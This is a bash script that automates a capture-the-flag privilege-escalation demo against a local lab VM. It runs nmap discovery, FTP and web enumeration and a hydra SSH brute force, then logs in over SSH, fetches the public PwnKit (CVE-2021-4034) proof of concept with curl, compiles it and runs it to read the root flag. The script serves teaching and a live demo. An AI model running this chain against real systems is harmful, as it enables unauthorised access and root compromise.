#!/usr/bin/env bash
# Runs the CHEATSHEET.md / AUDITME.md live audit end to end, logging each
# command and its output to a timestamped report file.
#
# Exists purely to make the live demo reproducible despite an unstable
# environment (Wi-Fi bridging, per-location interface names, slow
# unaccelerated VM boot/scans) - see "Why audit.sh exists" in AUDITME.md.
# It runs the same commands, in the same order, as the manual walkthrough;
# no changes were made to the challenge, the VM, or the exploit itself.
set -uo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$SCRIPT_DIR"

REPORT="$SCRIPT_DIR/audit_report_$(date +%Y%m%d_%H%M%S).txt"
# Auto-detect whichever interface currently owns the default route, so this
# works across locations (venue adapter, home Wi-Fi, etc.) without editing
# the script. Override with: IFACE=en0 ./audit.sh
IFACE="${IFACE:-$(route -n get default 2>/dev/null | awk '/interface:/{print $2}')}"
VM_NAME="01-Local1"
VM_IMAGE="$SCRIPT_DIR/01-Local1.utm.zip"
EXPECTED_SHA1="d4a40ca50044778ddc01a57ac16382e4140000e0"
POC_URL="https://raw.githubusercontent.com/arthepsy/CVE-2021-4034/main/cve-2021-4034-poc.c"

touch "$REPORT"

if [[ -z "$IFACE" ]]; then
  echo "Could not auto-detect a default-route network interface. Connect to a network first, or set IFACE explicitly (e.g. IFACE=en0 ./audit.sh)." >&2
  exit 1
fi

section() { printf '\n\n########## %s ##########\n' "$1" | tee -a "$REPORT"; }
note()    { printf '\n%s\n' "$1" | tee -a "$REPORT"; }
require() { command -v "$1" >/dev/null 2>&1; }

# Executes argv (never a shell string), streaming "$ desc" + output live to the
# terminal as well as the report - so the audience watching the terminal sees
# every command run in real time, not just section headers.
run() {
  local desc="$1"; shift
  printf '\n$ %s\n' "$desc" | tee -a "$REPORT"
  "$@" 2>&1 | tee -a "$REPORT"
  local status="${PIPESTATUS[0]}"
  printf '[exit: %d]\n' "$status" | tee -a "$REPORT"
  return 0
}

is_valid_ip() {
  local ip="$1"
  [[ "$ip" =~ ^([0-9]{1,3})\.([0-9]{1,3})\.([0-9]{1,3})\.([0-9]{1,3})$ ]] || return 1
  local octet
  for octet in "${BASH_REMATCH[@]:1}"; do
    (( octet <= 255 )) || return 1
  done
  return 0
}

echo "Audit report: $REPORT"

### 1. Repo content check
section "1. Repo content check"
run "ls -la README.md flag.png LICENSE" ls -la README.md flag.png LICENSE

### 2. Privilege escalation explanation (verbal / static)
section "2. Explain Privilege Escalation"
note "Privilege escalation: exploiting a bug, misconfiguration, or design flaw to gain
access rights beyond what an account is normally granted.
- Vertical: low-priv user -> higher priv (ftp -> root). What this VM demonstrates.
- Horizontal: same-level user accesses another user's resources without authorization.
Here: unprivileged ftp account (reached over SSH) abuses an unpatched SUID pkexec
(CVE-2021-4034 / PwnKit) to execute code as root. See README.md -> 'What is Privilege
Escalation?' for the full writeup."

### 3. VM image SHA1 check
section "3. Verify VM image SHA1"
if [[ -f "$VM_IMAGE" ]]; then
  ACTUAL_SHA1=$(sha1sum "$VM_IMAGE" 2>/dev/null | awk '{print $1}')
  printf '\n$ sha1sum %s\n%s\n' "$(basename "$VM_IMAGE")" "$ACTUAL_SHA1" >> "$REPORT"
  if [[ "$ACTUAL_SHA1" == "$EXPECTED_SHA1" ]]; then
    note "SHA1 OK ($ACTUAL_SHA1)"
  else
    note "SHA1 MISMATCH: expected $EXPECTED_SHA1, got $ACTUAL_SHA1"
  fi
else
  note "VM image not found at $(basename "$VM_IMAGE") - skipping SHA1 check."
fi

### 4. Boot VM and discover target IP (match the VM's known MAC address)
section "4. Boot VM and discover target IP"

require nmap || { note "nmap not found - aborting network steps."; exit 1; }

SUBNET_LINE=$(ifconfig "$IFACE" 2>/dev/null | awk '/inet /{print $2; exit}')
if [[ -z "$SUBNET_LINE" ]]; then
  note "Could not read an inet address from ifconfig $IFACE - aborting."
  exit 1
fi
SUBNET="$(echo "$SUBNET_LINE" | cut -d. -f1-3).0/24"
note "Host subnet on $IFACE: $SUBNET_LINE -> scanning $SUBNET"

# Matching by the VM's fixed MAC address is more reliable than diffing
# before/after scans - on a busy network (e.g. home Wi-Fi/LAN with many
# devices), unrelated hosts can blip in/out between scans and get mistaken
# for the VM. The -oG grepable format doesn't include MAC addresses, so we
# parse nmap's normal "Nmap scan report for <ip>" / "MAC Address: ..." pairs.
VM_MAC="${VM_MAC:-$(grep -A1 "MacAddress" "$SCRIPT_DIR/01-Local1.utm/config.plist" 2>/dev/null | grep -oE '[0-9A-Fa-f]{2}(:[0-9A-Fa-f]{2}){5}' | head -1)}"
if [[ -z "$VM_MAC" ]]; then
  note "Could not read the VM's MAC address from config.plist (UTM bundle not on this host) - will prompt for TARGET_IP manually instead of MAC-matching. Override with: VM_MAC=aa:bb:cc:dd:ee:ff ./audit.sh"
else
  note "VM MAC address: $VM_MAC"
fi

note "Boot \"$VM_NAME\" manually in UTM now (it's fine if it's already running)."
read -r -p "Press Enter once the VM is booted (or already running)... " _

RETRY_MAX=12
RETRY_INTERVAL=15
TARGET_IP=""

if [[ -n "$VM_MAC" ]]; then
  VM_MAC_LOWER=$(echo "$VM_MAC" | tr '[:upper:]' '[:lower:]')

  for attempt in $(seq 1 "$RETRY_MAX"); do
    note "Scanning for the VM's MAC address (attempt $attempt/$RETRY_MAX)..."
    SCAN_DESC="sudo nmap -sn -e $IFACE $SUBNET (attempt $attempt)"
    printf '\n$ %s\n' "$SCAN_DESC" | tee -a "$REPORT"
    SCAN_OUTPUT=$(sudo nmap -sn -e "$IFACE" "$SUBNET" 2>&1 | tee -a "$REPORT")

    CANDIDATE=$(awk -v mac="$VM_MAC_LOWER" '
      /^Nmap scan report for/ {
        match($0, /([0-9]{1,3}\.){3}[0-9]{1,3}/); ip=substr($0, RSTART, RLENGTH)
      }
      { line=tolower($0) }
      line ~ ("mac address: " mac) { print ip; exit }
    ' <<< "$SCAN_OUTPUT")

    if is_valid_ip "${CANDIDATE:-}"; then
      TARGET_IP="$CANDIDATE"
      note "VM found by MAC address after $attempt attempt(s): $TARGET_IP"
      break
    fi
    sleep "$RETRY_INTERVAL"
  done

  if ! is_valid_ip "${TARGET_IP:-}"; then
    note "Could not auto-discover target IP after $RETRY_MAX attempts (~$((RETRY_MAX * RETRY_INTERVAL))s)."
  fi
fi

if ! is_valid_ip "${TARGET_IP:-}"; then
  read -r -p "Enter TARGET_IP manually (must NOT be this host's own IP, $SUBNET_LINE): " TARGET_IP
fi

if ! is_valid_ip "${TARGET_IP:-}"; then
  note "TARGET_IP '${TARGET_IP:-}' is not a valid IPv4 address - aborting."
  exit 1
fi

if [[ "$TARGET_IP" == "$SUBNET_LINE" ]]; then
  note "TARGET_IP equals this host's own address ($SUBNET_LINE) - refusing to scan yourself. Aborting."
  exit 1
fi

note "TARGET_IP = $TARGET_IP"

### 5. Become root
section "5a. Port scan"
note "Refreshing sudo credentials before the full port scan (may prompt for your password)..."
sudo -v
note "Scanning all 65535 ports (not just the common 1000) so nothing is hiding on a non-standard port - this takes a few minutes; progress prints every 15s."
run "sudo nmap -sV -p- -v --stats-every 15s -e $IFACE $TARGET_IP" \
  sudo nmap -sV -p- -v --stats-every 15s -e "$IFACE" "$TARGET_IP"

section "5b. FTP enumeration"
run "nmap --script ftp-anon -p 21 $TARGET_IP" nmap -Pn --script ftp-anon -p 21 "$TARGET_IP"
run "curl ftp://$TARGET_IP/" curl --max-time 15 "ftp://$TARGET_IP/"
run "curl -v -Q 'SITE HELP' ftp://$TARGET_IP/" curl --max-time 15 -v -Q "SITE HELP" "ftp://$TARGET_IP/"

section "5c. Web enumeration"
if require gobuster && [[ -f /tmp/common.txt ]]; then
  run "gobuster dir -u http://$TARGET_IP/ -w /tmp/common.txt -x txt,php,html,bak,zip,tar,gz,sh,c,conf" \
    gobuster dir -u "http://$TARGET_IP/" -w /tmp/common.txt -x txt,php,html,bak,zip,tar,gz,sh,c,conf
else
  note "Skipped: gobuster and/or /tmp/common.txt wordlist not available."
fi

# This VM's sshd only offers the legacy ssh-rsa host key type, which modern
# OpenSSH clients disable by default - re-enable it explicitly for every ssh call.
# NumberOfPasswordPrompts=1 stops ssh from falling through to an interactive
# retry prompt on this terminal after sshpass's one auto-filled attempt fails.
SSH_OPTS=(-o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa \
  -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10 \
  -o NumberOfPasswordPrompts=1)

section "5d. SSH auth check"
run "ssh -o PreferredAuthentications=none $TARGET_IP" \
  ssh "${SSH_OPTS[@]}" -o PreferredAuthentications=none "$TARGET_IP"

section "5e. Credential brute-force"
printf 'ftp\nroot\nadmin\n' > /tmp/users.txt
printf 'ftp\nftp123\nadmin\npassword\n' > /tmp/passwords.txt
run "hydra -L /tmp/users.txt -P /tmp/passwords.txt -o /tmp/hydra_out.txt -t 4 ssh://$TARGET_IP" \
  hydra -L /tmp/users.txt -P /tmp/passwords.txt -o /tmp/hydra_out.txt -t 4 "ssh://$TARGET_IP"

FOUND_USER=""
FOUND_PASS=""
if [[ -f /tmp/hydra_out.txt ]]; then
  HYDRA_HIT=$(grep -m1 'login:' /tmp/hydra_out.txt || true)
  FOUND_USER=$(echo "$HYDRA_HIT" | grep -oE 'login: [^ ]+' | awk '{print $2}')
  FOUND_PASS=$(echo "$HYDRA_HIT" | grep -oE 'password: [^ ]+' | awk '{print $2}')
fi
if [[ ! "$FOUND_USER" =~ ^[A-Za-z0-9_.-]+$ ]] || [[ ! "$FOUND_PASS" =~ ^[A-Za-z0-9_.-]+$ ]]; then
  note "Could not parse credentials from hydra output; falling back to known ftp:ftp."
  FOUND_USER="ftp"
  FOUND_PASS="ftp"
fi
note "Using credentials: $FOUND_USER:$FOUND_PASS"

section "5f. Foothold + local enumeration + PwnKit exploit"
if ! require sshpass; then
  note "sshpass not installed. Install it with: brew install sshpass"
  note "Then re-run this script, or SSH in manually: ssh $FOUND_USER@$TARGET_IP"
else
  export SSHPASS="$FOUND_PASS"

  run "ssh (local enumeration) $FOUND_USER@$TARGET_IP" \
    sshpass -e ssh "${SSH_OPTS[@]}" "$FOUND_USER@$TARGET_IP" \
    'id; uname -a; sudo -l; find / -perm -4000 -type f 2>/dev/null; pkexec --version; dpkg -l | grep -i policykit'

  run "ssh (PwnKit exploit + flag) $FOUND_USER@$TARGET_IP" \
    sshpass -e ssh "${SSH_OPTS[@]}" "$FOUND_USER@$TARGET_IP" \
    "cd /tmp && curl -s -o poc.c '$POC_URL' && gcc poc.c -o poc && printf 'id\ncat /root/root.txt\nexit\n' | ./poc"

  unset SSHPASS
fi

### 6. Flag
section "6. Flag"
note "Captured inside the '5f. PwnKit exploit + flag' block above (id + cat /root/root.txt)."

### 7. Explain each exploit and its fix (quoted from README.md, kept in sync with it)
section "7. Explain each exploit and its fix"
if [[ -f "$SCRIPT_DIR/README.md" ]]; then
  awk '/^## Vulnerabilities Found/,/^## General Lessons/' "$SCRIPT_DIR/README.md" | sed '$d' >> "$REPORT"
else
  note "README.md not found - see AUDITME.md for the fix explanations."
fi

# Scrub the local username from the finished report (e.g. from `ls -la` owner
# columns) so it's shareable without exposing this machine's account name.
LOCAL_USER="$(whoami)"
if [[ -n "$LOCAL_USER" ]]; then
  sed -i '' "s/$LOCAL_USER/user/g" "$REPORT" 2>/dev/null || true
fi

echo
echo "Done. Full report: $REPORT"
